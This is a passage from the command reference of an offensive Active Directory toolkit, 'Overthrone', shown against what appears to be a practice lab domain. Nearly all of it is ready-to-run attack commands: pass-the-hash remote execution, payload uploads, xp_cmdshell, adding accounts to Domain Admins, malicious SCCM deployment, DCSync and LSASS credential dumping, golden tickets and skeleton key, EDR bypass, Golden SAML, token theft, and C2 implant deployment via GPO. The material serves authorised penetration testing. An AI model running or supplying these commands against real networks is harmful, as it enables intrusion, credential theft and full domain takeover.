same way `smbclient //host/share -U user%pass` does. Without `-s` the first
readable non-`IPC$` share is selected and printed.

```bash
ovt smb shell -t 192.168.57.10 -s SYSVOL -d DOMAIN -u USER -p PASS
smb: \> use NETLOGON
smb: \> ls *.ps1
smb: \> ls
smb: \> cd sevenkingdoms.local\scripts
smb: \> lcd /tmp/loot
smb: \> mask *.ps1
smb: \> recurse
smb: \> prompt
smb: \> mget *.ps1
smb: \> put payload.exe C$\Windows\Temp\payload.exe
smb: \> rename old.txt new.txt
smb: \> stat login.ps1
smb: \> du
smb: \> !ls -la
smb: \> exit
```

One-shot mode mirrors `smbclient -c`:

```bash
ovt smb shell -t 192.168.57.10 -s SYSVOL -c "ls; get sevenkingdoms.local/scripts/login.ps1; exit" \
  -d DOMAIN -u USER -p PASS -q
```

| Command | Notes |
|---|---|
| `ls [mask]` / `dir` / `list` | Long listing: DOS attribute column (`D`/`A` + `H`/`S`/`R`), size, mtime |
| `cd [dir]` / `pwd` | Remote directory (`.`, `..`, `\absolute` supported) |
| `lcd [dir]` / `lpwd` | Local directory used by `get`/`put` |
| `get <remote> [local]` | Single-file download (wildcards route to `mget`) |
| `put <local> [remote]` | Single-file upload (`remote` ending in `\` means "into this dir") |
| `mget <mask>` / `mput <mask>` | Wildcard transfer, honours `recurse` + `prompt` + `mask` |
| `more <file>` / `cat` | Print a file (hex dump if not UTF-8) |
| `du [dir]` | Disk usage (full tree when `recurse` is on) |
| `stat <file>` / `allinfo` | Attributes, size and timestamps |
| `del`/`rm`, `mkdir`/`md`, `rmdir`/`rd`, `rename`/`mv` | Mutations |
| `shares`, `use <share>`, `showconnect` | Share listing / switching / session info |
| `recurse`, `prompt`, `mask [pattern]` | smbclient option toggles |
| `reconnect`/`reset` | Re-establish the SMB session |
| `!<cmd>` | Run a command in the local shell |
| `help [cmd]`, `exit`/`quit`/`q` | Help and exit |

> `tarmode` and `setmode` are accepted for compatibility but are no-ops —
> Overthrone does not implement smbclient's tar/archive streaming or its
> client-side mode mapping.

---

## Remote Execution (`ovt exec`)

```bash
# Auto-detect best method
ovt exec --target 192.168.57.10 --command "whoami /all" -d sevenkingdoms.local -u vagrant -p vagrant

# Force a specific method
ovt exec --target 192.168.57.10 --command "ipconfig /all" --method psexec
ovt exec --target 192.168.57.10 --command "hostname" --method wmiexec
ovt exec --target 192.168.57.10 --command "net user" --method winrm
ovt exec --target 192.168.57.10 --command "dir C:\" --method smbexec

# Pass-the-Hash (NTLM hash auth)
ovt exec --target 192.168.57.10 --command "whoami" -d sevenkingdoms.local -u Administrator \
  -A hash --nt-hash dd4592176bb3f58eea4e87a8f0eaf270

# Pass-the-Ticket (Kerberos ticket auth)
ovt exec --target 192.168.57.10 --command "whoami" -d sevenkingdoms.local -u Administrator \
  -A ticket --ticket ./Administrator@cifs_DC01@DOMAIN.ccache

# Target IP bypass (skip DNS resolution)
ovt exec --target DC01.local --target-ip 192.168.57.10 --command "whoami" \
  -d sevenkingdoms.local -u vagrant -p vagrant
```

| Flag | Default | What it does |
|---|---|---|
| `--method`, `-m` | `auto` | `auto`, `psexec`, `smbexec`, `wmiexec`, `winrm` |
| `--target`, `-t` | required | Target host |
| `--command`, `-c` | required | Command to execute |
| `--target-ip` | none | IP for SMB connection (bypasses DNS) |
| `-A`, `--auth-method` | `password` | `password`, `hash`, `ticket` |
| `--nt-hash` | none | NTLM hash for PtH |
| `--ticket` | none | Kerberos ticket file (ccache/kirbi) |

| Method | Protocol | Notes |
|---|---|---|
| `auto` | Best available | Tries WinRM -> WMI -> SMB -> PsExec |
| `psexec` | DCE/RPC + SMB | Creates a service. Loud but reliable |
| `smbexec` | SCM over SMB | Service-based, slightly sneakier |
| `wmiexec` | DCOM/WMI | WMI semi-interactive, Windows-only |
| `winrm` | WS-Management | Native Windows remote management |

**Output display:** Successful execution shows byte count. Empty output shows diagnostic tips (WS2025 sandbox may block file creation). Failed execution shows `[!]` with failure reason.

**SMB error diagnostics:** File operations (`smb get`, `smb put`) now show targeted error messages:
- `STATUS_OBJECT_PATH_NOT_FOUND` (0xC000003A): suggests parent directory may not exist
- `STATUS_ACCESS_DENIED` (0xC0000022): suggests checking user permissions on the share

---

## Interactive Remote Shell (`ovt shell`)

Persistent remote session on a target.

```bash
# WinRM shell (default)
ovt shell --target 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# SMB-based shell
ovt shell --target 192.168.57.10 --shell-type smb

# WMI-based shell
ovt shell --target 192.168.57.10 --shell-type wmi
```

| Flag | Default | What it does |
|---|---|---|
| `--target`, `-t` | required | Target host |
| `--shell-type`, `-T` | `winrm` | `winrm`, `smb`, `wmi` |

---

## NXC Host Checker (`ovt nxc`)

Aliases: `ovt netexec`, `ovt cme`.

NetExec/CrackMapExec-style multi-protocol host checker. Supports SMB, LDAP, WinRM, RPC, PostgreSQL (`psql`), and MSSQL checks with concurrent host scanning.

```bash
# Check SMB on a single host
ovt nxc smb 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Check all protocols on a host
ovt nxc all 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Sweep a /24 with SMB checks
ovt nxc smb 192.168.57.0/24 -d sevenkingdoms.local -u vagrant -p vagrant

# LDAP-only check (RootDSE probe)
ovt nxc ldap 192.168.57.10

# WinRM check
ovt nxc winrm 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# RPC endpoint mapper check
ovt nxc rpc 192.168.57.10

# Multiple targets
ovt nxc smb 192.168.57.10,192.168.57.198,192.168.57.200 \
  -d sevenkingdoms.local -u vagrant -p vagrant

# Only show positive results
ovt nxc smb 192.168.57.0/24 -d sevenkingdoms.local -u vagrant -p vagrant --only-positive

# PostgreSQL check (TLS probe, version, optional query and file transfer)
ovt nxc psql 192.168.57.50 -u postgres -p postgres --query "SELECT version()"
ovt nxc psql 192.168.57.50 -u postgres -p postgres --get-file /etc/passwd ./passwd
ovt nxc psql 192.168.57.50 -u postgres -p postgres --put-file ./shell.so /tmp/shell.so

# MSSQL check (TDS login, version, sysadmin)
ovt nxc mssql 192.168.57.100 -u sa -p 'sa' --query "SELECT @@version"

# Built-in modules
ovt nxc smb 192.168.57.10 --list-modules
ovt nxc smb 192.168.57.10 --module smb-signing,smb-v1
ovt nxc smb 192.168.57.10 -u vagrant -p vagrant --module smb-admin
ovt nxc smb 192.168.57.10 -u vagrant -p vagrant --module safe-shares

# LDAP modules with module options (-o KEY=VALUE)
ovt nxc ldap 192.168.57.10 -u vagrant -p vagrant --module ldap-ous,get-scriptpath,unconstrained-delegation
ovt nxc ldap 192.168.57.10 -u vagrant -p vagrant --module tombstone -o ACTION=query
ovt nxc ldap 192.168.57.10 -u vagrant -p vagrant --module modify-group -o GROUP="Domain Admins" USER=alice ACTION=add

# MSSQL modules
ovt nxc mssql 192.168.57.100 -u sa -p 'sa' --module mssql-get-sid,mssql-list-backups,mssql-local-hashes
```

SMB output includes: dialect, signing requirement, SMBv1 acceptance, host name, domain, functional level, and `(Pwn3d!)` admin marker.

| Flag | Default | What it does |
|---|---|---|
| `protocol` | required | `smb`, `ldap`, `winrm`, `rpc`, `psql`, `mssql`, or `all` |
| `targets` | required | Host(s), CIDR, comma/space separated |
| `--only-positive` | `false` | Only print hosts with results |
| `--module` | | Built-in module name(s), comma separated |
| `--list-modules` | `false` | List the built-in module registry |
| `-o`, `--option` | | Module option `KEY=VALUE` (repeatable) |
| `--query` | | SQL query after `psql`/`mssql` login |
| `--database` | `postgres` / `master` | Database for `psql`/`mssql` checks |
| `--get-file REMOTE LOCAL` | | Download after `psql` login (repeatable) |
| `--put-file LOCAL REMOTE` | | Upload after `psql` login (repeatable) |

Module options: `tombstone` (`ACTION=query|secrets|restore|delete`, `ID=<guid>` for restore, `DN=<dn>` for delete), `add-user` (`NAME`, `PASSWORD`, `OU`, `DELETE=true`), `modify-group` (`GROUP`, `USER`, `ACTION=add|remove`), `mssql-databases` (`DATABASE`).

---

## MSSQL Operations (`ovt mssql`)

Aliases: `ovt sql`.

```bash
# Execute a SQL query
ovt mssql query --target 192.168.57.100 --query "SELECT @@version" -d sevenkingdoms.local -u sa -p 'sa'

# Execute OS command via xp_cmdshell
ovt mssql xp-cmd-shell --target 192.168.57.100 --command "whoami"

# Enumerate linked servers
ovt mssql linked-servers --target 192.168.57.100

# Enable xp_cmdshell
ovt mssql enable-xp-cmd-shell --target 192.168.57.100

# Check if xp_cmdshell is enabled
ovt mssql check-xp-cmd-shell --target 192.168.57.100

# NetExec mssql parity: domain SID, backups, local SQL login hashes
ovt mssql get-sid --target 192.168.57.100
ovt mssql list-backups --target 192.168.57.100
ovt mssql local-hashes --target 192.168.57.100
```

| Subcommand | Flags | What it does |
|---|---|---|
| `query` | `--target`/`-t` (required), `--query`/`-q` (required), `--database`/`-D` (default: `master`) | Execute SQL query |
| `xp-cmd-shell` | `--target`/`-t` (required), `--command`/`-c` (required) | OS command via xp_cmdshell |
| `linked-servers` | `--target`/`-t` (required) | Enumerate linked servers |
| `enable-xp-cmd-shell` | `--target`/`-t` (required) | Enable xp_cmdshell |
| `check-xp-cmd-shell` | `--target`/`-t` (required) | Check xp_cmdshell status |
| `get-sid` | `--target`/`-t` (required) | Query the domain SID (`SUSER_SID`) |
| `list-backups` | `--target`/`-t` (required) | List backups from `msdb.dbo.backupset` |
| `local-hashes` | `--target`/`-t` (required) | Dump local SQL login hashes from `sys.sql_logins` |

---

## ACL/DACL Abuse (`ovt acl`)

Aliases: `ovt dacl`.

ACL-based privilege escalation: force-change passwords, add group members, write DACLs.

```bash
# Force-change a user's password
ovt acl force-password --target vagrant --password 'NewPass123!' \
  -H 192.168.57.10 -d sevenkingdoms.local -u admin -p 'Pass!'

# Add a member to a group
ovt acl add-member --group "CN=Domain Admins,CN=Users,DC=sevenkingdoms,DC=local" \
  --member "CN=vagrant,CN=Users,DC=sevenkingdoms,DC=local"

# Remove a member from a group
ovt acl remove-member --group "CN=Domain Admins,CN=Users,DC=sevenkingdoms,DC=local" \
  --member "CN=vagrant,CN=Users,DC=sevenkingdoms,DC=local"

# Grant GenericAll to a trustee on a target object
ovt acl write-dacl --target "CN=KINGSLANDING,OU=Domain Controllers,DC=sevenkingdoms,DC=local" \
  --trustee vagrant

# Write an SPN on a target user (for Kerberoasting)
ovt acl write-spn --target "CN=svc_backup,CN=Users,DC=sevenkingdoms,DC=local" \
  --spn "MSSQLSvc/db01.sevenkingdoms.local"

# Remove an SPN from a target user
ovt acl remove-spn --target "CN=svc_backup,CN=Users,DC=sevenkingdoms,DC=local" \
  --spn "MSSQLSvc/db01.sevenkingdoms.local"

# Enumerate abusable ACLs for a SID
ovt acl enum --sid S-1-5-21-...-1105
```

| Subcommand | Flags | What it does |
|---|---|---|
| `force-password` | `--target`/`-t` (required), `--password`/`-p` (required) | Force-change a user's password |
| `add-member` | `--group`/`-g` (required), `--member`/`-m` (required) | Add member to group |
| `remove-member` | `--group`/`-g` (required), `--member`/`-m` (required) | Remove member from group |
| `write-dacl` | `--target`/`-t` (required), `--trustee` (required) | Grant GenericAll to trustee on target |
| `write-spn` | `--target`/`-t` (required), `--spn`/`-s` (required) | Write SPN on target user |
| `remove-spn` | `--target`/`-t` (required), `--spn`/`-s` (required) | Remove SPN from target user |
| `enum` | `--sid` (optional) | Enumerate abusable ACLs |

---

## SCCM Abuse (`ovt sccm`)

Aliases: `ovt mecm`.

```bash
# Enumerate SCCM configuration
ovt sccm enum --site-server sccm01.sevenkingdoms.local

# Client push abuse
ovt sccm abuse --site-server sccm01.sevenkingdoms.local --technique client-push

# Deploy a malicious application
ovt sccm deploy --collection "All Systems" --app-name "Legit Update" --payload ./payload.exe
```

| Subcommand | Flags | What it does |
|---|---|---|
| `enum` | `--site-server`/`-s` | Enumerate SCCM configuration |
| `abuse` | `--site-server`/`-s` (required), `--technique`/`-t` (default: `client-push`) | Abuse SCCM client push/deployment |
| `deploy` | `--collection`/`-c` (required), `--app-name`/`-a` (required), `--payload`/`-P` (required) | Deploy a malicious application |

---

## Crack Hash Cracking (`ovt crack`)

Offline hash cracking with embedded wordlist, rules, and rayon parallelism.

```bash
# Crack a single NTLM hash against wordlist
ovt crack --hash "8846f7eaee8fb117ad06bdd830b7586c" --wordlist rockyou.txt

# Crack kerberoast hash
ovt crack --hash "\$krb5tgs\$23\$*user\$domain\$spn*\$<hash>" --wordlist rockyou.txt

# Crack from a file
ovt crack --file kerberoast_hashes.txt

# Thorough mode with custom wordlist
ovt crack --file hashes.txt --mode thorough --wordlist /usr/share/wordlists/rockyou.txt

# Crack with hashcat GPU (if installed)
ovt crack --hash-file ./hashes.txt --wordlist rockyou.txt --hashcat --hashcat-path "C:\hashcat\hashcat.exe"

# Limit candidates (fast mode)
ovt crack --file hashes.txt --mode fast --max-candidates 100000

# Crack and output to file
ovt crack --hash-file ./kerberoast_hashes.txt --wordlist rockyou.txt --outfile cracked.txt
```

| Flag | Default | What it does |
|---|---|---|
| `--hash`, `-s` | | Single hash string |
| `--file`, `-f` | | File with hashes (one per line) |
| `--mode`, `-M` | `default` | `fast`, `default`, `thorough` |
| `--wordlist`, `-W` | embedded 10K | Custom wordlist |
| `--max-candidates` | `0` (unlimited) | Max candidates to try |
| `--hashcat` | `false` | Use hashcat GPU backend |
| `--hashcat-path` | | Path to hashcat executable |

---

## Offline Secrets (`ovt secrets`)

Parse registry hive files offline (SAM, SECURITY, SYSTEM) and stolen
NTDS.dit databases.

```bash
# Dump SAM hashes from hive files
ovt secrets sam --sam ./SAM --system ./SYSTEM

# Dump LSA secrets
ovt secrets lsa --security ./SECURITY --system ./SYSTEM

# Dump cached domain credentials (DCC2)
ovt secrets dcc2 --security ./SECURITY --system ./SYSTEM

# Impacket secretsdump.py offline-NTDS workflow: parse the ESENT page tree,
# recover the PEK list (RC4 legacy + WS2016+ AES) from the boot key, and emit
# secretsdump-format hash lines + Kerberos AES keys / WDigest / cleartext
ovt secrets ntds-dit --ntds ./ntds.dit --system ./SYSTEM
ovt secrets ntds --ntds ./ntds.dit --bootkey 0c8e...64hex -o secretsdump.out
# With tombstoned (deleted) objects included
ovt secrets ntds-dit --ntds ./ntds.dit --system ./SYSTEM --include-deleted

# Remote DPAPI backup keys (elevated DC account required)
ovt secrets backupkeys --target dc01.sevenkingdoms.local -d sevenkingdoms.local -u vagrant -p vagrant --export-dir ./backupkeys

# Derive inter-realm trust keys (clear password or LSA_AUTH_INFORMATION hex)
ovt secrets trust --from-domain sevenkingdoms.local --to-domain north.local --clear-password 'TrustP@ss1'
```

| Subcommand | Required Flags | What it does |
|---|---|---|
| `sam` | `--sam`, `--system` | Dump SAM hashes |
| `lsa` | `--security`, `--system` | Dump LSA secrets |
| `dcc2` | `--security`, `--system` | Dump cached domain credentials |
| `ntds-dit` (alias `ntds`) | `--ntds`, `--system` or `--bootkey` | Offline NTDS.dit ESE parser: PEK decryption, NTLM/LM history, AES keys, cleartext; `-o` writes file, `--include-deleted` keeps tombstones |

**LSA DPAPI key records:** the SECURITY hive carries the machine and user
DPAPI root keys, so `ovt secrets lsa` surfaces them as decoded records:

- `G$DPAPI_MACHINE_KEY` (machine DPAPI backup key), `G$DPAPI_USER_KEY`,
  and `G$BCKKEYLINK\{GUID}` links in the LSA secret stream.
- A `G$DPAPI_MACHINE_KEY` entry yields a **DPAPI domain backup key**
  (pvk-style RSA blob) -- the same thing mimikatz's
  `lsadump::secrets` / dpapi `masterkey` hunt needs. Captured backup keys
  decrypt every synced masterkey file offline (Chrome/Edge cookies,
  CREDMAN blobs): `ovt vault` reads exported keys via `--backup-key-file`.
- Programmatic surface identical to the CLI parse:
  `overthrone_core::crypto::dpapi::parse_masterkey_file_bytes()` parses
  a stolen masterkey file, and the secretsdump LSA parser returns decoded
  `DpapiKeyRecord`s (`parse_dpapi_key_secret()` in
  `overthrone_core::proto::secretsdump`), so tooling can chain
  hive -> backup key -> masterkey decryption without leaving Rust.

---

## GPP Decryption (`ovt gpp`)

Decrypt Group Policy Preferences cpassword values.

```bash
# Decrypt from a GPP XML file
ovt gpp --file Groups.xml

# Decrypt a raw cpassword string
ovt gpp --cpassword "edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+..."
```

---

## Session Management (`ovt session`)

```bash
# List all saved sessions
ovt session list

# Show session details
ovt session show corp.local-192.168.57.10

# Session info summary
ovt session info corp.local-192.168.57.10

# Delete a session
ovt session delete corp.local-192.168.57.10

# Clean old sessions (older than N days/hours/minutes)
ovt session clean --older-than 7d

# Get session file path
ovt session path corp.local-192.168.57.10

# Show session statistics
ovt session stats

# Alias: sessions
ovt sessions list
```

---

## Configuration (`ovt config`)

Alias: `ovt cfg`.

```bash
# Initialize config file with defaults
ovt config init
ovt config init --force    # Overwrite existing

# Show current configuration
ovt config show

# Show config file path
ovt config path

# Set a configuration value
ovt config set dc_host 192.168.57.10
ovt config set domain sevenkingdoms.local
ovt config set username vagrant
ovt config set auth_method password
ovt config set verbose true

# Unset a configuration value
ovt config unset auth_method

# Edit config in $EDITOR
ovt config edit

# Save current CLI flags as defaults
ovt config save

# Profile management
ovt config profile list
ovt config profile show goad-light
ovt config profile create goad-light
ovt config profile create goad-light --force
ovt config profile set goad-light dc_host 192.168.57.10
ovt config profile set goad-light domain sevenkingdoms.local
ovt config profile set goad-light username vagrant
ovt config profile set goad-light auth_method password
ovt config profile unset goad-light verbose
ovt config profile delete goad-light
ovt config profile use goad-light
ovt config profile clone goad-light goad-light-copy
ovt config profile path

# Alias: cfg
ovt cfg show
ovt cfg set domain sevenkingdoms.local
```

---

## Interactive Shell REPL (`ovt shell`)

Start the full REPL with rustyline, tab completion, command history, and syntax highlighting.

```bash
# Start REPL
ovt shell

# Within the REPL:
help                          # Show help
use forge/golden              # Load golden ticket module
set domain sevenkingdoms.local  # Set module option
set krbtgt-hash <hash>
set sid S-1-5-21-<sid>
run                           # Execute the forged ticket

use forge/silver              # Switch to silver ticket module
set spn cifs/kingslanding.sevenkingdoms.local
run

use skeleton                  # Load skeleton key module
set dc-host 192.168.57.10
set domain sevenkingdoms.local
set username administrator
run

# Remote shell commands:
connect 192.168.57.10         # Connect to target via WinRM/SMB/WMI
disconnect                    # Disconnect from target
exec whoami                   # Execute command on connected target
upload ./payload.exe C$\Temp\  # Upload file to target
download C$\Temp\output.txt   # Download file from target

# Session management:
sessions                      # List active sessions
bg                            # Background current session
fg 1                          # Foreground session 1

# Windows commands:
whoami                        # Show current user on target
hostname                      # Show target hostname
pwd / ls / cd                 # File system navigation
getuid                        # Show current user SID
getpid                        # Show current process ID
ps                            # List processes
steal_token <pid>             # Steal token from process
rev2self                      # Revert to self token

# Module system:
use kerberos                  # Kerberos module
use smb                       # SMB module
use graph                     # Graph analysis module
use reaper                    # Assessment module
enum                          # Enumerate active directory
```

---

## TUI Viewer (`ovt tui`)

Aliases: `ovt ui`.

```bash
# Terminal UI with attack graph visualization
ovt tui -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# View-only mode (load saved graph JSON)
ovt tui --graph ./bloodhound_data/graph.json
ovt tui --graph-dir ./bloodhound_data/           # Load multi-file graph

# Load a previous graph without crawling
ovt tui --domain sevenkingdoms.local --load graph.json --crawl false

# With specific bind address for viewer server
ovt tui --bind 127.0.0.1

# With TLS (required for non-loopback)
ovt tui --bind 0.0.0.0 --tls-cert ./cert.pem --tls-key ./key.pem
```

| Flag | Default | What it does |
|---|---|---|
| `--domain`, `-d` | required | Domain to crawl |
| `--crawl`, `-c` | `true` | Start crawler automatically |
| `--load`, `-l` | none | Load graph from previous JSON export |

---

## Wizard (`ovt wizard`)

Interactive or autonomous AD kill-chain wizard. Supports TUI (click-based), headless CLI, session resume, and Q-learning adaptive mode.

### CLI Wizard (Headless / Autonomous)

```bash
# Full automated attack chain
ovt wizard -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Resume from saved session
ovt wizard -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --from-session corp.local-192.168.57.10

# Resume from checkpoint
ovt wizard --resume ./checkpoints/wiz_session.json

# Skip enumeration - load state from previous run
ovt wizard --target DA --skip-enum --from-file enum.json

# Fully automated - no pauses
ovt wizard --target DA --dc-host 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --no-pause

# Dry run (assess without exploitation)
ovt wizard -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --dry-run

# NTLM hash authentication (PtH)
ovt wizard -H 192.168.57.10 -d sevenkingdoms.local -u Administrator --nt-hash dd4592176bb3f58eea4e87a8f0eaf270
```

| Flag | Default | What it does |
|---|---|---|
| `--target`, `-t` | (auto) | Goal: `"Domain Admins"`, `"ntds"`, hostname, username |
| `-H` / `--dc-host` | (env: OT_DC_HOST) | Domain controller IP |
| `-d` / `--domain` | (env: OT_DOMAIN) | Domain FQDN |
| `-u` / `--username` | (env: OT_USERNAME) | Username |
| `-p` / `--password` | (env: OT_PASSWORD) | Password |
| `--nt-hash` | (env: OT_NT_HASH) | NTLM hash for PtH |
| `--resume` | none | Resume from checkpoint JSON |
| `--from-session` | none | Resume from saved engagement session |
| `--checkpoint-dir` | `./checkpoints` | Directory for checkpoint files |
| `--skip-enum` | `false` | Skip enumeration (requires `--from-file`) |
| `--from-file` | none | Load previous enumeration state JSON |
| `--no-pause` | `false` | Don't pause between stages |
| `--no-auto-crack` | `false` | Don't prompt for hash cracking |
| `--pause-timeout` | `300` | Seconds before auto-continuing (0 = wait forever) |
| `--max-stage` | `loot` | Maximum stage to reach |
| `--exec-method`, `-m` | `auto` | Preferred execution method |
| `--stealth` | `false` | Low-noise mode |
| `--dry-run` | `false` | Plan only |
| `--jitter-ms` | `1000` | Jitter between operations |
| `--ldaps` | `false` | Use LDAPS |
| `--timeout` | `30` | Per-step timeout (seconds) |

### TUI Wizard (Interactive Click-Based Mode)

Launch the full interactive TUI wizard with mouse support. Select modules by clicking, configure targets in the Target Config tab, and watch execution in real-time. **No credentials required at launch** -- fill them in the TUI form.

```bash
# Launch TUI wizard
ovt wizard --tui

# Or set credentials via env vars (TUI form is pre-filled)
export OT_DC_HOST=192.168.57.10 OT_DOMAIN=sevenkingdoms.local OT_USERNAME=vagrant OT_PASSWORD=vagrant
ovt wizard --tui
```

> **How it works:** The TUI presents 11 attack categories with 76 modules -- Credential, Ticket, Execution, Lateral, PostEx, CVE, Coercion, Enum, AMSI/EDR Bypass, PowerUpSQL, and PowerView. Navigate to Target Config (Tab key), fill in DC/Domain/Username/Password, select modules, and press `R` to execute. Credentials can also be set via env vars before launch.

**TUI Keyboard Controls:**

| Key | Action |
|---|---|
| `j` / `k` or `Up` / `Down` | Move between items |
| `Enter` | Open category / Edit field |
| `Space` | Toggle module selection (in sub-menus) |
| `a` | Select all modules in category |
| `d` | Deselect all modules in category |
| `Tab` | Switch between Menu and Target Config |
| `R` | Run all selected modules |
| `b` / `Esc` | Go back to previous screen |
| `q` | Quit |

**TUI Mouse Controls:**

| Mouse Action | Effect |
|---|---|
| **Scroll Wheel Up** | Move up in menu / scroll content |
| **Scroll Wheel Down** | Move down in menu / scroll content |
| **Left Click** | Select item under cursor |
| **Left Click (same item)** | Enter edit mode (Target Config) / Toggle selection (Module list) |
| **Right Click** | Toggle module selection (in sub-menus) |
| **Left Drag** | Scroll log content (Results/Running screens) |

**TUI Screens:**

| Screen | Description |
|---|---|
| **Main Menu** | 11 color-coded attack categories with module counts |
| **Category Sub-menus** | Toggle individual modules with checkboxes |
| **AMSI/EDR Bypass** | AMSI patch, ETW suppress, EDR assess, NTDLL unhook, driver enumerate |
| **PowerUpSQL** | Instance discover, login check, syslog check, linked servers, GPO abuse, sa brute |
| **PowerView** | Domain/forest/user/group/computer/GPO enumeration, ACL analysis, trusts |
| **Target Config** | Editable form for DC, Domain, Username, Password, NT Hash, Wordlist, Output Dir |
| **Running** | Live execution log |
| **Results** | Scrollable results viewer |

---

## C2 Integration (`ovt c2`)

Connect to Cobalt Strike, Sliver, or Havoc teamservers.

```bash
# Connect to Sliver (mTLS)
ovt c2 connect sliver 192.168.57.200 31337 --config ./operator.cfg

# Connect to Cobalt Strike
ovt c2 connect cs 192.168.57.200 50050 --password 'teamserver_pass'

# Connect to Havoc
ovt c2 connect havoc 192.168.57.200 40056 --token 'api_token_here'

# Named channel + skip TLS verify
ovt c2 connect sliver 192.168.57.200 31337 --config ./operator.cfg --name ops1 --skip-verify

# Check C2 status
ovt c2 status

# Execute command on a beacon/session
ovt c2 exec <session_id> "whoami /all"
ovt c2 exec <session_id> "Get-Process" --powershell

# Deploy implant to a target
ovt c2 deploy default 192.168.57.10 http-listener

# List listeners
ovt c2 listeners default

# List C2 listeners
ovt c2 list

# Start a new C2 listener
ovt c2 start --type http --port 8080

# Stop a C2 listener
ovt c2 stop --id 1

# Deploy implant via GPO
ovt c2 deploy -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant --implant beacon.exe --method gpo

# Disconnect
ovt c2 disconnect all
```

---

## Azure Operations (`ovt azure`)

Aliases: `ovt entra`, `ovt aad`.

```bash
# Enumerate hybrid identity configuration
ovt azure enum -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Check for Azure AD Seamless SSO
ovt azure sso -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Seamless SSO abuse - Kerberos ticket to Azure AD token
ovt azure seamless-sso -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant

# Golden SAML - forge SAML assertion with ADFS cert
ovt azure golden-saml -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
ovt azure golden-saml --upn "admin@sevenkingdoms.local"

# PRT theft - extract Primary Refresh Tokens from TokenBroker cache
ovt azure prt-theft -H 192.168.57.10 -d sevenkingdoms.local -u vagrant -p vagrant
```

| Subcommand | Flags | What it does |
|---|---|---|
| `enum` | | Enumerate hybrid identity configuration (Azure AD Connect, SeamlessSSO, ADFS) |
| `sso` | | Check for Azure AD Seamless SSO |
| `seamless-sso` | | Seamless SSO abuse via AZUREADSSOACC$ |
| `golden-saml` | `--upn` (default: `admin@corp.local`) | Forge SAML assertion with ADFS cert |
| `prt-theft` | | Extract PRT from Windows TokenBroker cache |

---

## Viewer Server (`ovt viewer`)

```bash
# Start the viewer web server
ovt viewer --host 127.0.0.1 --port 8080

# With authentication
ovt viewer --host 127.0.0.1 --port 8080 --user admin --password "change-me"

# With TLS
ovt viewer --host 127.0.0.1 --port 8443 --tls-cert ./cert.pem --tls-key ./key.pem

# Load bloodhound data directory
ovt viewer --host 127.0.0.1 --port 8080 --bh-dir ./bloodhound_data
```

---

## Built-in Module System (`ovt module`)

List, info, run, and run-parallel for registered built-in modules.

```bash
# List all modules
ovt module list

# Filter by category
ovt module list --category dump

# Show module details
ovt module info sam-dump

# Run a module against a target
ovt module run procdump -t 192.168.57.10 --params '{"dump_path":"C:\\Windows\\Temp\\lsass.dmp"}'

# Run a module against multiple targets in parallel
ovt module run-parallel sam-dump -t 192.168.57.10,192.168.57.22 --concurrency 5
```

### Available Modules

| Module | Category | Description |
|---|---|---|
| `winrm-exec` | Execute | Remote command execution via WinRM |
| `smb-exec` | Execute | Remote command execution via SMBExec |
| `psexec` | Execute | Remote execution via PsExec |
| `wmi-exec` | Execute | Remote execution via WMI |
| `atexec` | Execute | Remote execution via Scheduled Tasks |
| `rdp` | Scan | Check if RDP (port 3389) is open |
| `procdump` | Dump | Dump LSASS via Procdump |
| `lsassy` | Dump | Credential dumping from LSASS |
| `sam-dump` | Dump | Dump SAM registry hive |
| `lsa-dump` | Dump | Dump LSA secrets |
| `ntds-dump` | Dump | DCSync NTDS.dit via MS-DRSR |
| `bloodhound` | Enum | LDAP collection for BloodHound |
| `kerberoast` | Kerberos | Kerberoast SPN accounts |
| `asreproast` | Kerberos | AS-REP roast no-preauth accounts |
| `laps` | Enum | Read LAPS passwords |
| `gpp` | Secrets | Decrypt GPP cpasswords |
| `coerce` | Coerce | Coerce authentication (MS-EFSRPC/MS-RPRN) |
| `nslookup` | Scan | DNS resolution and domain discovery |
| `zerologon` | Scan | CVE-2020-1472 check via MS-NRPC |

### Module Usage Examples

```bash
# DCSync single user (stealth)
ovt module run ntds-dump -t 192.168.57.10 --params '{"user":"krbtgt"}'

# DCSync full domain
ovt module run ntds-dump -t 192.168.57.10 --params '{"all":true}'

# Zerologon check (no creds)
ovt module run zerologon -t 192.168.57.10

# Kerberoast with NT hash
ovt --nt-hash aad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0 \
  module run kerberoast -t 192.168.57.10

# BloodHound LDAP enumeration
ovt module run bloodhound -t 192.168.57.10 --nt-hash <hash>
```

---

## Plugin System (`ovt plugin`)

Aliases: `ovt plug`.

```bash
# List loaded plugins
ovt plugin list

# Plugin info
ovt plugin info smart-spray

# Execute a plugin command
ovt plugin exec spray-smart -- --targets users.txt --password 'Season2026!'

# Load/unload plugins
ovt plugin load ./plugins/custom_scanner.wasm
ovt plugin unload custom-scanner
ovt plugin enable custom-scanner
ovt plugin disable custom-scanner
```

---

## Engagement Reporting (`ovt report`)

Turn carnage into compliance documents.

```bash
# Markdown report
ovt report --input engagement.json --output report.md --format markdown

# JSON report
ovt report --input engagement.json --output findings.json --format json

# PDF report
ovt report --input engagement.json --output executive.pdf --format pdf
```

| Flag | Default | What it does |
|---|---|---|
| `--input` | `engagement.json` | Input engagement state file |
| `--output`, `-o` | `report.md` | Output report file |
| `--format`, `-F` | `markdown` | `markdown`, `pdf`, `json` |

---

## Environment Diagnostics (`ovt doctor`)

Aliases: `ovt check`, `ovt env`.

Check dependencies, connectivity, and environment before an engagement.

```bash
# Run all checks
ovt doctor

# Specific checks with target DC
